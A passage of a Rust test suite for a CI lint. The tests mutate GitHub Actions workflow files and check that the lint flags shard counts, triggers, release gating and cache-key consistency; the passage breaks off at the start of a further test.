    fn every_full_matrix_shard_runs() {
        assert_eq!(ci_job::E2E_FULL_SHARDS, 6);
        every_way_a_shard_drops_out_is_red(
            ci_job::E2E_FULL_WORKFLOW,
            ci_job::E2E_FULL,
            ci_job::E2E_FULL_SHARDS,
            "XTASK_CI_E2E_SHARD",
            "e2e-full (Playwright",
        );
    }

    /// The frontend unit tier runs in `FRONTEND_UNIT_SHARDS` shards, held to the same rule, and
    /// the roll-up needs it, which is every shard's result.
    #[test]
    fn every_frontend_unit_shard_counts_toward_the_roll_up() {
        assert_eq!(ci_job::FRONTEND_UNIT_SHARDS, 3);
        every_way_a_shard_drops_out_is_red(
            CI_WORKFLOW,
            ci_job::FRONTEND_UNIT,
            ci_job::FRONTEND_UNIT_SHARDS,
            "XTASK_CI_FRONTEND_UNIT_SHARD",
            "frontend unit (app vitest · mobile vitest",
        );
        let p = mutated(CI_WORKFLOW, "            - frontend-unit\n", "");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-result` must `needs: frontend-unit`")),
            "{p:?}"
        );
    }

    /// The test tier's nextest run is split in `TEST_SHARDS` shards, held to the same rule, and
    /// the roll-up needs it, which is every shard's result.
    #[test]
    fn every_test_shard_counts_toward_the_roll_up() {
        assert_eq!(ci_job::TEST_SHARDS, 3);
        every_way_a_shard_drops_out_is_red(
            CI_WORKFLOW,
            ci_job::TEST,
            ci_job::TEST_SHARDS,
            "XTASK_CI_TEST_SHARD",
            "test (nextest",
        );
        let p = mutated(CI_WORKFLOW, "            - test\n", "");
        assert!(
            p.iter()
                .any(|m| m.contains("`ci-result` must `needs: test`")),
            "{p:?}"
        );
    }

    /// The nightly full set keeps a failed test's protocol capture, once and as `1`; a pull
    /// request's e2e run declares none.
    #[test]
    fn only_the_full_matrix_declares_the_protocol_capture() {
        let on = "                  E2E_PROTOCOL_CAPTURE: \"1\"\n";
        let shard = "                  XTASK_CI_E2E_SHARD: ${{ matrix.shard }}/";
        let full = ci_job::E2E_FULL_WORKFLOW;
        assert!(real(full).contains(on), "{full} declares the capture");
        for (to, found) in [
            (String::new(), "found []"),
            (
                on.replace("\"1\"", "\"0\""),
                "found [\"E2E_PROTOCOL_CAPTURE: \\\"0\\\"\"]",
            ),
            (
                format!("{on}{on}"),
                "found [\"E2E_PROTOCOL_CAPTURE: \\\"1\\\"\", \"E2E_PROTOCOL_CAPTURE: \\\"1\\\"\"]",
            ),
        ] {
            let p = mutated(full, on, &to);
            assert!(
                p.iter().any(|m| m.contains("job `e2e-full`")
                    && m.contains("for the e2e protocol capture")
                    && m.contains(found)),
                "{to:?}: {p:?}"
            );
        }
        let src = real(CI_WORKFLOW);
        let at = src.find(shard).expect("ci.yml's e2e job passes its shard");
        let end = at + src[at..].find('\n').unwrap() + 1;
        let armed = format!("{}{on}{}", &src[..end], &src[end..]);
        let job = parse(&armed)
            .unwrap()
            .jobs
            .into_iter()
            .find(|j| j.id == ci_job::E2E)
            .unwrap();
        let p = shard_problems(CI_WORKFLOW, &job, ci_job::E2E_SHARDS);
        assert!(
            p.iter().any(|m| m.contains("job `e2e`")
                && m.contains("must declare [] for the e2e protocol capture")),
            "{p:?}"
        );
    }

    /// DL-716 item 3, DL-766 item 2: the whole matrix runs weekly on Monday, on dispatch, and when
    /// the release calls it, never on a pull request or a push. Any other cadence is red. Its
    /// concurrency group is its own: a called workflow sees the caller's name in
    /// `github.workflow`, so a group built from it would join the release's group. Each mutation
    /// is red, and red through the lint's scan.
    #[test]
    fn the_full_matrix_runs_weekly_on_dispatch_and_when_called() {
        let src = real(ci_job::E2E_FULL_WORKFLOW);
        assert_eq!(e2e_full_problems(Some(&src)), Vec::<String>::new());
        assert!(!e2e_full_problems(None).is_empty(), "a missing file is red");
        for (from, to, want) in [
            (
                "    workflow_dispatch:\n",
                "    workflow_dispatch:\n    pull_request:\n",
                "pull_request",
            ),
            (
                "    workflow_dispatch:\n",
                "    workflow_dispatch:\n    push:\n",
                "push",
            ),
            ("    workflow_call:\n", "", "workflow_call"),
            ("    workflow_dispatch:\n", "", "workflow_dispatch"),
            ("\"0 6 * * 1\"", "\"0 6 */2 * *\"", "weekly on Monday"),
            ("\"0 6 * * 1\"", "\"0 6 * * *\"", "weekly on Monday"),
            ("\"0 6 * * 1\"", "\"0 6 * * 2\"", "weekly on Monday"),
            ("\"0 6 * * 1\"", "\"0 6 1 * 1\"", "weekly on Monday"),
            (
                "        - cron: \"0 6 * * 1\"\n",
                "        - cron: \"0 6 * * 1\"\n        - cron: \"0 7 * * 1\"\n",
                "one",
            ),
            (
                "group: e2e-full-${{ github.ref }}",
                "group: ${{ github.workflow }}-${{ github.ref }}",
                "github.workflow",
            ),
        ] {
            assert!(src.contains(from), "anchor `{from}` absent");
            let m = src.replacen(from, to, 1);
            let p = e2e_full_problems(Some(&m));
            assert!(p.iter().any(|x| x.contains(want)), "{from:?}: {p:?}");
            let d = tree_with(&[(ci_job::E2E_FULL_WORKFLOW, m.as_str())]);
            let p = scan(d.path()).unwrap();
            assert!(
                p.iter()
                    .any(|x| x.starts_with(ci_job::E2E_FULL_WORKFLOW) && x.contains(want)),
                "scan, {from:?}: {p:?}"
            );
        }
    }

    /// Every parsed workflow in the real tree, by repository-relative path.
    fn parsed_workflows() -> Vec<(String, Workflow)> {
        every_workflow()
            .into_iter()
            .map(|(f, src)| {
                let wf = parse(&src).unwrap_or_else(|e| panic!("{f}: {e:#}"));
                (f, wf)
            })
            .collect()
    }

    /// A scheduled run that fails notifies nobody by itself, so every workflow with a `schedule:`
    /// is on scheduled-failure.yml's watch list, by the `name:` `workflow_run` matches. Dropping
    /// any one is red, a scheduled workflow with no name is red, and the scan runs the rule.
    #[test]
    fn every_scheduled_workflow_is_watched_for_failure() {
        let all = parsed_workflows();
        let watcher_src = real(ci_job::SCHEDULED_FAILURE_WORKFLOW);
        let watcher = parse(&watcher_src).unwrap();
        assert_eq!(
            scheduled_watch_problems(&all, &watcher),
            Vec::<String>::new()
        );
        let scheduled: Vec<String> = all
            .iter()
            .filter(|(_, wf)| events(wf).unwrap().iter().any(|e| e == "schedule"))
            .map(|(_, wf)| wf.name.clone().unwrap())
            .collect();
        for name in [
            "security",
            "coverage",
            "upstream-advisories",
            "cache-warm",
            "e2e-full",
        ] {
            assert!(scheduled.iter().any(|n| n == name), "{name}: {scheduled:?}");
        }
        for name in &scheduled {
            let line = format!("            - {name}\n");
            let dropped = watcher_src.replacen(&line, "", 1);
            assert_ne!(dropped, watcher_src, "{name} is on the list");
            let p = scheduled_watch_problems(&all, &parse(&dropped).unwrap());
            assert!(
                p.iter().any(|m| m.contains(&format!("`{name}`"))),
                "{name}: {p:?}"
            );
            let d = tree_with(&[(ci_job::SCHEDULED_FAILURE_WORKFLOW, dropped.as_str())]);
            let p = scan(d.path()).unwrap();
            assert!(
                p.iter()
                    .any(|m| m.contains(&format!("`{name}`")) && m.contains("scheduled")),
                "scan, {name}: {p:?}"
            );
        }
        // The list reader: blank lines and comments inside the list are skipped, the list ends at
        // the next key, and a form it does not read is refused, never read as empty.
        let read = |on: &str| {
            parse(&format!("on:\n{on}jobs:\n"))
                .map_err(|e| format!("{e:#}"))
                .and_then(|wf| watched_workflows(&wf))
        };
        assert_eq!(
            read(
                "    workflow_run:\n        workflows:\n            - a\n\n            \
                 # a note\n            - \"b\"\n        types:\n            - completed\n"
            ),
            Ok(vec!["a".to_owned(), "b".to_owned()])
        );
        assert!(read("    workflow_run:\n        workflows: [a, b]\n").is_err());
        assert!(read("    workflow_run:\n        workflows:\n            a\n").is_err());
        assert!(read("    workflow_run:\n        types: [completed]\n").is_err());
        let mut nameless = parsed_workflows();
        for (f, wf) in &mut nameless {
            if f == ci_job::COVERAGE_WORKFLOW {
                wf.name = None;
            }
        }
        let p = scheduled_watch_problems(&nameless, &watcher);
        assert!(
            p.iter()
                .any(|m| m.starts_with(ci_job::COVERAGE_WORKFLOW) && m.contains("name")),
            "{p:?}"
        );
    }

    /// DL-716 item 3: the release publishes only after the whole matrix passes. The release
    /// calls e2e-full.yml as a job, and every other job needs it, directly or through a job that
    /// does; an `if:` that runs a job whatever its needs ended as would publish past a red run.
    #[test]
    fn the_release_publishes_only_after_the_full_matrix() {
        let src = real(ci_job::RELEASE_WORKFLOW);
        assert_eq!(release_problems(&src), Vec::<String>::new());
        let tauri_needs = "        name: tauri (${{ matrix.os }})\n        needs: e2e-full\n";
        let cli_needs = "        name: cli (${{ matrix.target }})\n        needs: e2e-full\n";
        for (from, to, want) in [
            (
                tauri_needs,
                "        name: tauri (${{ matrix.os }})\n",
                "`tauri`",
            ),
            (
                cli_needs,
                "        name: cli (${{ matrix.target }})\n",
                "`cli`",
            ),
            (
                "        uses: ./.github/workflows/e2e-full.yml\n",
                "        uses: ./.github/workflows/other.yml\n",
                "e2e-full.yml",
            ),
            (
                tauri_needs,
                "        name: tauri (${{ matrix.os }})\n        needs: e2e-full\n        \
                 if: ${{ always() }}\n",
                "`tauri`",
            ),
        ] {
            assert!(src.contains(from), "anchor `{from}` absent");
            let p = release_problems(&src.replacen(from, to, 1));
            assert!(p.iter().any(|m| m.contains(want)), "{from:?}: {p:?}");
        }
        let d = tree_with(&[(
            ci_job::RELEASE_WORKFLOW,
            src.replacen(tauri_needs, "        name: tauri (${{ matrix.os }})\n", 1)
                .as_str(),
        )]);
        let p = scan(d.path()).unwrap();
        assert!(
            p.iter()
                .any(|m| m.starts_with(ci_job::RELEASE_WORKFLOW) && m.contains("`tauri`")),
            "scan: {p:?}"
        );
    }

    /// DL-676 item 7: a merge into main runs only the cache warm.
    #[test]
    fn a_checking_workflow_that_runs_on_push_is_red() {
        for file in [CI_WORKFLOW, SECURITY_WORKFLOW] {
            let p = mutated(
                file,
                "    pull_request:\n",
                "    pull_request:\n    push:\n",
            );
            assert!(
                p.iter().any(|m| m.contains("runs on `push`")),
                "{file}: {p:?}"
            );
        }
    }

    /// GitHub reads `push` in every YAML form, so the rule does: scalar, flow sequence, flow
    /// mapping, block sequence and block mapping, quoted or not. A form it cannot read is red,
    /// never a pass. Controls: the same forms without `push` are clean.
    #[test]
    fn a_push_trigger_in_any_yaml_form_is_red() {
        let ci = "on:\n    pull_request:\n    # A dispatched run selects every job.\n    \
                  workflow_dispatch:\n";
        let red = [
            "on: push\n",
            "on: \"push\"\n",
            "on: [push, pull_request]\n",
            "on: [ pull_request , 'push' ]\n",
            "on: {push: {branches: [main, 'a,b']}, pull_request: null}\n",
            "on: {pull_request, push}\n",
            "on:\n    - pull_request\n    - push\n",
            "on:\n    pull_request:\n    push: # main only\n        branches: [main]\n",
            "on:\n    \"push\":\n",
        ];
        for form in red {
            let p = mutated(CI_WORKFLOW, ci, form);
            assert!(
                p.iter().any(|m| m.contains("runs on `push`")),
                "{form:?}: {p:?}"
            );
        }
        let clean = [
            "on: pull_request\n",
            "on: [pull_request, workflow_dispatch]\n",
            "on: {pull_request: {branches: [push]}, workflow_dispatch: {}}\n",
            "on:\n    - pull_request\n",
            "on:\n    pull_request:\n        branches: [push]\n",
        ];
        for form in clean {
            let p = mutated(CI_WORKFLOW, ci, form);
            assert!(
                !p.iter()
                    .any(|m| m.contains("push`") || m.contains("cannot be read")),
                "{form:?}: {p:?}"
            );
        }
        for form in [
            "on: [push, pull_request\n",
            "on: {push: [x}\n",
            "on: Push!\n",
        ] {
            let p = mutated(CI_WORKFLOW, ci, form);
            assert!(
                p.iter().any(|m| m.contains("triggers cannot be read")),
                "{form:?}: {p:?}"
            );
        }
        // The flow forms are filters too.
        let p = mutated(CI_WORKFLOW, ci, "on: {pull_request: {paths: [app/]}}\n");
        assert!(p.iter().any(|m| m.contains("`paths:`")), "{p:?}");
    }

    /// The warm cache is useful only while its key is the one the test job restores.
    #[test]
    fn a_cache_warm_key_that_drifts_from_the_test_job_is_red() {
        let ci = real(CI_WORKFLOW);
        let full = real(ci_job::E2E_FULL_WORKFLOW);
        let warm = real(ci_job::CACHE_WARM_WORKFLOW);
        let both = |ci: &str, full: &str, warm: &str| {
            cache_warm_problems(
                &[(CI_WORKFLOW, ci), (ci_job::E2E_FULL_WORKFLOW, full)],
                warm,
            )
        };
        let cache_warm_problems = |ci: &str, warm: &str| both(ci, &full, warm);
        assert_eq!(cache_warm_problems(&ci, &warm), Vec::<String>::new());
        for (from, to, want) in [
            (
                "shared-key: workspace-test\n                  cache-on-failure",
                "shared-key: other\n                  cache-on-failure",
                "`shared-key`",
            ),
            ("toolchain: 1.99.0", "toolchain: 1.98.0", "`toolchain`"),
            (
                "CARGO_PROFILE_TEST_DEBUG: \"0\"",
                "CARGO_PROFILE_TEST_DEBUG: \"1\"",
                "env",
            ),
        ] {
            let p = cache_warm_problems(&ci, &warm.replacen(from, to, 1));
            assert!(p.iter().any(|m| m.contains(want)), "{from}: {p:?}");
        }
        let p = cache_warm_problems(&ci.replacen("save-if: false", "save-if: true", 1), &warm);
        assert!(p.iter().any(|m| m.contains("save-if: false")), "{p:?}");
        // Each restoring job is held on its own: a key, or a save, changed in that job alone is
        // red and names it.
        for (file, id) in WARM_CACHE_JOBS {
            let src = if file == CI_WORKFLOW { &ci } else { &full };
            let at = src
                .find(&format!("\n    {id}:\n"))
                .unwrap_or_else(|| panic!("{file} has a `{id}` job"));
            let in_job = |from: &str, to: &str| {
                let off = at
                    + src[at..]
                        .find(from)
                        .unwrap_or_else(|| panic!("{id}: {from}"));
                let m = format!("{}{to}{}", &src[..off], &src[off + from.len()..]);
                if file == CI_WORKFLOW {
                    both(&m, &full, &warm)
                } else {
                    both(&ci, &m, &warm)
                }
            };
            let p = in_job("shared-key: workspace-test", "key: own");
            assert!(
                p.iter()
                    .any(|m| m.contains("`shared-key`") && m.contains(&format!(" {id} job"))),
                "{id}: {p:?}"
            );
            let p = in_job("save-if: false", "save-if: true");
            assert!(
                p.iter()
                    .any(|m| m.contains(&format!("the {id} job must restore"))),
                "{id}: {p:?}"
            );
        }
        // The full matrix's env is held too, not only ci.yml's.
        let p = both(
            &ci,
            &full.replacen(
                "CARGO_PROFILE_TEST_DEBUG: \"0\"",
                "CARGO_PROFILE_TEST_DEBUG: \"1\"",
                1,
            ),
            &warm,
        );
        assert!(
            p.iter()
                .any(|m| m.contains("e2e-full.yml's e2e-full job's is")),
            "{p:?}"
        );
    }

    /// The key hashes the rustc of every toolchain in the rustup home, so each job under the
    /// warm's shared key, the warm included, installs into the one pinned home: one without it,
    /// with another, with a step that moves it, or hashing before the toolchain is installed,
    /// computes a key that follows the runner image rather than the pin.
    #[test]
    fn a_warm_cache_job_off_the_pinned_rustup_home_is_red() {
        let ci = real(CI_WORKFLOW);
        let full = real(ci_job::E2E_FULL_WORKFLOW);
        let warm = real(ci_job::CACHE_WARM_WORKFLOW);
        let check = |ci: &str, full: &str, warm: &str| {
            cache_warm_problems(
                &[(CI_WORKFLOW, ci), (ci_job::E2E_FULL_WORKFLOW, full)],
                warm,
            )
        };
        assert_eq!(check(&ci, &full, &warm), Vec::<String>::new());
        let line = format!("            RUSTUP_HOME: {PINNED_RUSTUP_HOME}\n");
        // (file, job, source holding it, which occurrence of the line is that job's)
        let jobs: [(&str, &str, &str, usize); 5] = [
            (ci_job::CACHE_WARM_WORKFLOW, ci_job::CACHE_WARM, &warm, 0),
            (CI_WORKFLOW, SELECTOR_JOB, &ci, 0),
            (CI_WORKFLOW, "test", &ci, 1),
            (CI_WORKFLOW, ci_job::E2E, &ci, 2),
            (ci_job::E2E_FULL_WORKFLOW, ci_job::E2E_FULL, &full, 0),
        ];
        for (file, _, src, _) in &jobs {
            let n = jobs.iter().filter(|(f, ..)| f == file).count();
            assert_eq!(src.matches(&line).count(), n, "{file}");
        }
        let with = |file: &str, mutated: &str| match file {
            f if f == CI_WORKFLOW => check(mutated, &full, &warm),
            f if f == ci_job::E2E_FULL_WORKFLOW => check(&ci, mutated, &warm),
            _ => check(&ci, &full, mutated),
        };
        let other = line.replace(PINNED_RUSTUP_HOME, "/home/runner/.rustup");
        for (file, id, src, n) in jobs {
            let short = file.rsplit('/').next().unwrap();
            let named = |p: &[String], what: &str| {
                p.iter()
                    .any(|m| m.starts_with(&format!("{short}: the {id} job")) && m.contains(what))
            };
            let p = with(file, &replace_nth(src, &line, "", n));
            assert!(named(&p, "`RUSTUP_HOME` is None"), "{id} absent: {p:?}");
            let p = with(file, &replace_nth(src, &line, &other, n));
            assert!(named(&p, "\"/home/runner/.rustup\""), "{id} other: {p:?}");
            // The toolchain installed after rust-cache has hashed the home.
            let at = src
                .find(&format!("\n    {id}:\n"))
                .unwrap_or_else(|| panic!("{file} has a `{id}` job"));
            let tc = "            - name: Install Rust toolchain\n";
            let tc_at = at + src[at..].find(tc).expect("toolchain step");
            let tc_end = tc_at
                + tc.len()
                + src[tc_at + tc.len()..]
                    .find("            - ")
                    .expect("a step after the toolchain");
            let toolchain = &src[tc_at..tc_end];
            let without = format!("{}{}", &src[..tc_at], &src[tc_end..]);
            let cache = at + without[at..].find(RUST_CACHE).expect("a rust-cache step");
            let after = cache
                + without[cache..]
                    .find("\n            - ")
                    .expect("a later step")
                + 1;
            let moved = format!("{}{toolchain}{}", &without[..after], &without[after..]);
            let p = with(file, &moved);
            assert!(
                named(&p, "installs the toolchain at step"),
                "{id} order: {p:?}"
            );
        }
        // A step that moves the home is red, naming the step.
        let tc = "            - name: Install Rust toolchain\n";
        let at = ci.find("\n    test:\n").unwrap();
        let tc_at = at + ci[at..].find(tc).unwrap() + tc.len();
        let moved = format!(
            "{}              env:\n                  RUSTUP_HOME: /tmp/elsewhere\n{}",
            &ci[..tc_at],
            &ci[tc_at..]
        );
        let p = check(&moved, &full, &warm);
        assert!(
            p.iter().any(
                |m| m.contains("step `Install Rust toolchain` of the test job")
                    && m.contains("`RUSTUP_HOME`")
            ),
            "{p:?}"
        );
        // Declared once for the whole workflow is the same declaration.
        let wf_level = full.replacen(&line, "", 1).replacen(
            "\nenv:\n",
            &format!("\nenv:\n    RUSTUP_HOME: {PINNED_RUSTUP_HOME}\n"),
            1,
        );
        let p = check(&ci, &wf_level, &warm);
        assert!(
            !p.iter().any(|m| m.contains("e2e-full job")),
            "workflow-level home refused: {p:?}"
        );
    }

    /// `src` with the `n`th occurrence (from 0) of `from` replaced by `to`.
    fn replace_nth(src: &str, from: &str, to: &str, n: usize) -> String {
        let (at, _) = src
            .match_indices(from)
            .nth(n)
            .unwrap_or_else(|| panic!("occurrence {n} of `{from}` absent"));
        format!("{}{to}{}", &src[..at], &src[at + from.len()..])
    }

    /// The warm workflow is a key input rust-cache does not hash, so its own hash goes in
    /// `prefix-key` on the warm's two steps and on every step restoring its shared key: one left
    /// off, or hashing another file, is a key the other side never computes.
    #[test]
    fn a_prefix_key_off_the_warm_file_hash_is_red() {
        let line = format!("                  prefix-key: {}\n", warm_prefix_key());
        let files = [
            (CI_WORKFLOW, 3),
            (ci_job::E2E_FULL_WORKFLOW, 1),
            (ci_job::CACHE_WARM_WORKFLOW, 2),
        ];
        let srcs: Vec<String> = files.iter().map(|(f, _)| real(f)).collect();
        for ((f, n), s) in files.iter().zip(&srcs) {
            assert_eq!(s.matches(&line).count(), *n, "{f}");
        }
        let with = |which: usize, mutated: &str| {
            let sources: Vec<(&str, &str)> = files
                .iter()
                .zip(&srcs)
                .enumerate()
                .map(|(i, ((f, _), s))| (*f, if i == which { mutated } else { s.as_str() }))
                .collect();
            warm_prefix_problems(&sources)
        };
        assert_eq!(with(usize::MAX, ""), Vec::<String>::new());
        let other = line.replace("cache-warm.yml')", "ci.yml')");
        let cases: Vec<(usize, String, String)> = vec![
            (
                0,
                replace_nth(&srcs[0], &line, "", 0),
                "the changes job".into(),
            ),
            (
                0,
                replace_nth(&srcs[0], &line, "", 1),
                "the test job".into(),
            ),
            (0, replace_nth(&srcs[0], &line, "", 2), "the e2e job".into()),
            (
                1,
                replace_nth(&srcs[1], &line, "", 0),
                "the e2e-full job".into(),
            ),
            (
                0,
                replace_nth(&srcs[0], &line, &other, 1),
                "the test job".into(),
            ),
            (
                2,
                replace_nth(&srcs[2], &line, "", 0),
                "the lookup step".into(),
            ),
            (
                2,
                replace_nth(&srcs[2], &line, "", 1),
                "the saving step".into(),
            ),
            (2, srcs[2].replace(&line, &other), "the lookup step".into()),
        ];
        for (which, src, want) in cases {
            let p = with(which, &src);
            for m in &p {
                eprintln!("RED: {m}");
            }
            assert!(
                p.iter()
                    .any(|m| m.contains(&want) && m.contains("prefix-key")),
                "{want}: {p:?}"
            );
        }
        // The saving step's shared key is the one restorers hit, so a lookup under another key
        // does not hide a restorer that drifted.
        let lookup_elsewhere = replace_nth(
            &srcs[2],
            "shared-key: workspace-test",
            "shared-key: elsewhere",
            0,
        );
        let test_bare = replace_nth(&srcs[0], &line, "", 1);
        let p = warm_prefix_problems(&[
            (files[0].0, test_bare.as_str()),
            (files[1].0, srcs[1].as_str()),
            (files[2].0, lookup_elsewhere.as_str()),
        ]);
        assert!(
            p.iter()
                .any(|m| m.contains("the test job") && m.contains("prefix-key")),
            "{p:?}"
        );
        // The scan holds every workflow file to it, one no list names included. A job named
        // like the warm's, outside the warm's file, is a restorer and named as one.
        let step = "        runs-on: ubuntu-24.04\n        steps:\n            - uses: \
                    Swatinem/rust-cache@6323deb102c322ba6fcbdcafc7e3dddab59af2b6\n              \
                    with:\n                  shared-key: workspace-test\n                  \
                    save-if: false\n";
        let other = format!(
            "on: pull_request\npermissions: read-all\njobs:\n    other:\n{step}    {}:\n{step}",
            ci_job::CACHE_WARM
        );
        let d = tree_with(&[(".github/workflows/other.yml", other.as_str())]);
        let p = scan(d.path()).unwrap();
        for m in p.iter().filter(|m| m.contains("prefix-key")) {
            eprintln!("RED: {m}");
        }
        for job in ["other", ci_job::CACHE_WARM] {
            let head = format!("other.yml: the {job} job");
            assert!(
                p.iter()
                    .any(|m| m.starts_with(&head) && m.contains("prefix-key")),
                "{head}: {p:?}"
            );
        }
    }

    /// cache-warm's problems with its restorers as they are on disk and `warm` as given.
    fn warm_problems(warm: &str) -> Vec<String> {
        let (ci, full) = (real(CI_WORKFLOW), real(ci_job::E2E_FULL_WORKFLOW));
        cache_warm_problems(
            &[(CI_WORKFLOW, &ci), (ci_job::E2E_FULL_WORKFLOW, &full)],
            warm,
        )
    }

    /// `warm` with `from` replaced once, the anchor asserted present.
    fn warm_with(from: &str, to: &str) -> Vec<String> {
        let warm = real(ci_job::CACHE_WARM_WORKFLOW);
        assert!(warm.contains(from), "mutation anchor `{from}` absent");
        warm_problems(&warm.replacen(from, to, 1))
    }

    /// (a) The warm decides inside its job whether to build, never by a workflow-level path filter,
    /// in either form, on any trigger.
    #[test]
    fn a_path_filter_on_cache_warm_is_red() {
        assert_eq!(
            warm_problems(&real(ci_job::CACHE_WARM_WORKFLOW)),
            Vec::<String>::new()
        );
        let has = |p: &[String], t: &str| {
            p.iter()
                .any(|m| m.contains(&format!("workflow-level `{t}")) && m.contains("cache key"))
        };
        let p = warm_with(
            "            - main\n",
            "            - main\n        paths:\n            - Cargo.lock\n",
        );
        assert!(has(&p, "paths:"), "push paths: {p:?}");
        let p = warm_with(
            "    workflow_dispatch:\n",
            "    workflow_dispatch:\n        paths-ignore: [docs/**]\n",
        );
        assert!(has(&p, "paths-ignore:"), "dispatch paths-ignore: {p:?}");
        let warm = real(ci_job::CACHE_WARM_WORKFLOW);
        let at = warm.find("\non:\n").expect("block-form `on:`");
        let end = warm[at + 1..]
            .find("\n\n")
            .expect("a blank line ends `on:`")
            + at
            + 1;
        let flow = format!(
            "{}\non: {{push: {{branches: [main], paths: [Cargo.lock]}}}}{}",
            &warm[..at],
            &warm[end..]
        );
        let p = warm_problems(&flow);
        assert!(has(&p, "paths:"), "flow form: {p:?}");
    }

    /// (b) The lookup computes the saving step's key: same action, same key inputs, no env of its
    /// own, after the toolchain, and it never saves.
    #[test]
    fn a_cache_warm_lookup_off_the_saving_key_is_red() {
        let lookup = "              with:\n                  shared-key: workspace-test\n                  lookup-only: true\n";
        for (from, to, want) in [
            (
                "lookup-only: true",
                "lookup-only: false",
                "one rust-cache step with `lookup-only: true`",
            ),
            (
                lookup,
                "              with:\n                  shared-key: other\n                  lookup-only: true\n",
                "lookup step's key inputs",
            ),
            (
                lookup,
                "              with:\n                  shared-key: workspace-test\n                  env-vars: EXTRA\n                  lookup-only: true\n",
                "lookup step's key inputs",
            ),
            (
                lookup,
                "              env:\n                  CARGO_PROFILE_TEST_DEBUG: \"1\"\n              with:\n                  shared-key: workspace-test\n                  lookup-only: true\n",
                "carries its own `env:`",
            ),
            ("                  save-if: false\n", "", "`save-if: false`"),
            ("id: cache-lookup", "id: other", "lookup step's `id:`"),
            (
                "dtolnay/rust-toolchain@",
                "dtolnay/other-toolchain@",
                "not before the lookup",
            ),
        ] {
            let p = warm_with(from, to);
            assert!(p.iter().any(|m| m.contains(want)), "{to:?}: {p:?}");
        }
        // A lookup through another rust-cache version computes another key.
        let warm = real(ci_job::CACHE_WARM_WORKFLOW);
        let pin = "Swatinem/rust-cache@6323deb102c322ba6fcbdcafc7e3dddab59af2b6";
        assert_eq!(
            warm.matches(pin).count(),
            2,
            "lookup and save share one pin"
        );
        let p = warm_problems(&warm.replacen(
            pin,
            "Swatinem/rust-cache@0000000000000000000000000000000000000000",
            1,
        ));
        assert!(
            p.iter().any(|m| m.contains("one version computes one key")),
            "{p:?}"
        );
        // Order: the lookup decides before the save, and no action between them can move the key.
        let lookup_step = &warm[warm
            .find("            - name: Look up the cache key\n")
            .unwrap()
            ..warm.find("            - name: Free runner disk\n").unwrap()];
        let swapped = warm.replacen(lookup_step, "", 1).replacen(
            "            - name: Install cargo-nextest\n",
            &format!("{lookup_step}            - name: Install cargo-nextest\n"),
            1,
        );
        let p = warm_problems(&swapped);
        assert!(
            p.iter()
                .any(|m| m.contains("the saving step comes before the lookup")),
            "{p:?}"
        );
        let p = warm_with(
            "            - name: Cache cargo build artifacts\n",
            &format!(
                "            - name: Install other\n              if: {CACHE_MISS_IF}\n              uses: other/action@0000000000000000000000000000000000000000\n\n            - name: Cache cargo build artifacts\n"
            ),
        );
        assert!(
            p.iter().any(|m| m.contains("`uses: other/action@")
                && m.contains("between the lookup and the saving step")),
            "{p:?}"
        );
        // The env the key hashes is the workflow's, held equal to the restorers' by the env rule.
        let p = warm_with(
            "CARGO_PROFILE_TEST_DEBUG: \"0\"",
            "CARGO_PROFILE_TEST_DEBUG: \"1\"",
        );
        assert!(
            p.iter().any(|m| m.contains("the env rust-cache hashes")),
            "{p:?}"
        );
    }

    /// (c) Every step after the lookup runs only on a miss: dropping the gate from any one of them,
    /// or weakening it to a form a failed lookup skips, is red and names that step.
    #[test]
    fn a_cache_warm_step_not_gated_on_the_lookup_miss_is_red() {
        let warm = real(ci_job::CACHE_WARM_WORKFLOW);
        let line = format!("              if: {CACHE_MISS_IF}\n");
        let gated: Vec<usize> = warm.match_indices(&line).map(|(at, _)| at).collect();
        let wf = parse(&warm).unwrap();
        let job = wf.jobs.iter().find(|j| j.id == ci_job::CACHE_WARM).unwrap();
        let l = job
            .steps
            .iter()
            .position(|s| s.id.as_deref() == Some(CACHE_LOOKUP_ID))
            .expect("a lookup step");
        let after = &job.steps[l + 1..];
        assert_eq!(
            gated.len(),
            after.len(),
            "one gate per step after the lookup"
        );
        assert!(
            after.len() >= 4,
            "disk, cache, nextest and checks follow the lookup"
        );
        for (at, step) in gated.iter().zip(after) {
            let name = step.name.as_deref().unwrap();
            for to in [
                String::new(),
                "              if: steps.cache-lookup.outputs.cache-hit == 'false'\n".to_owned(),
            ] {
                let m = format!("{}{to}{}", &warm[..*at], &warm[at + line.len()..]);
                let p = warm_problems(&m);
                assert!(
                    p.iter()
                        .any(|m| m.contains(&format!("step `{name}` runs after the lookup"))),
                    "{name} {to:?}: {p:?}"
                );
            }
        }
    }

    /// (c) A step placed before the lookup escapes its gate, so only the checkout and the
    /// toolchain the key hashes may come first: the build moved ahead of the lookup, with no setup
    /// after it for the entry-point rule to catch, is red and names it.
    #[test]
    fn a_cache_warm_step_moved_before_the_lookup_is_red() {
        let warm = real(ci_job::CACHE_WARM_WORKFLOW);
        let cut = |src: &str, from: &str, to: &str| {
            let a = src.find(from).unwrap_or_else(|| panic!("anchor `{from}`"));
            let b = src.find(to).unwrap_or_else(|| panic!("anchor `{to}`"));
            (src[a..b].to_owned(), format!("{}{}", &src[..a], &src[b..]))
        };
        let (_, no_disk) = cut(
            &warm,
            "            - name: Free runner disk\n",
            "            - name: Cache cargo build artifacts\n",
        );
        let checks = format!(
            "            - name: Checks\n              run: cargo xtask ci-job {}\n\n",
            ci_job::CACHE_WARM
        );
        let gated_checks = format!(
            "            - name: Checks\n              if: {CACHE_MISS_IF}\n              run: \
             cargo xtask ci-job {}\n",
            ci_job::CACHE_WARM
        );
        assert!(no_disk.contains(&gated_checks), "the anchor moved");
        let moved = no_disk.replacen(&gated_checks, "", 1).replacen(
            "            # The key hashes the rustc",
            &format!("{checks}            # The key hashes the rustc"),
            1,
        );
        let p = warm_problems(&moved);
        assert!(
            p.iter()
                .any(|m| m.contains("step `Checks` comes before the lookup")),
            "{p:?}"
        );
        // Setup ahead of the lookup is red too: it runs on a hit.
        let (disk, rest) = cut(
            &warm,
            "            - name: Free runner disk\n",
            "            - name: Cache cargo build artifacts\n",
        );
        let early = rest.replacen(
            "            - name: Install Rust toolchain\n",
            &format!(
                "{}            - name: Install Rust toolchain\n",
                disk.replacen(&format!("              if: {CACHE_MISS_IF}\n"), "", 1)
            ),
            1,
        );
        let p = warm_problems(&early);
        assert!(
            p.iter()
                .any(|m| m.contains("step `Free runner disk` comes before the lookup")),
            "{p:?}"
        );
    }

    /// Each security.yml cache saves only off pull requests; one that saves on them, or says
    /// nothing, is red and names its job.
    #[test]
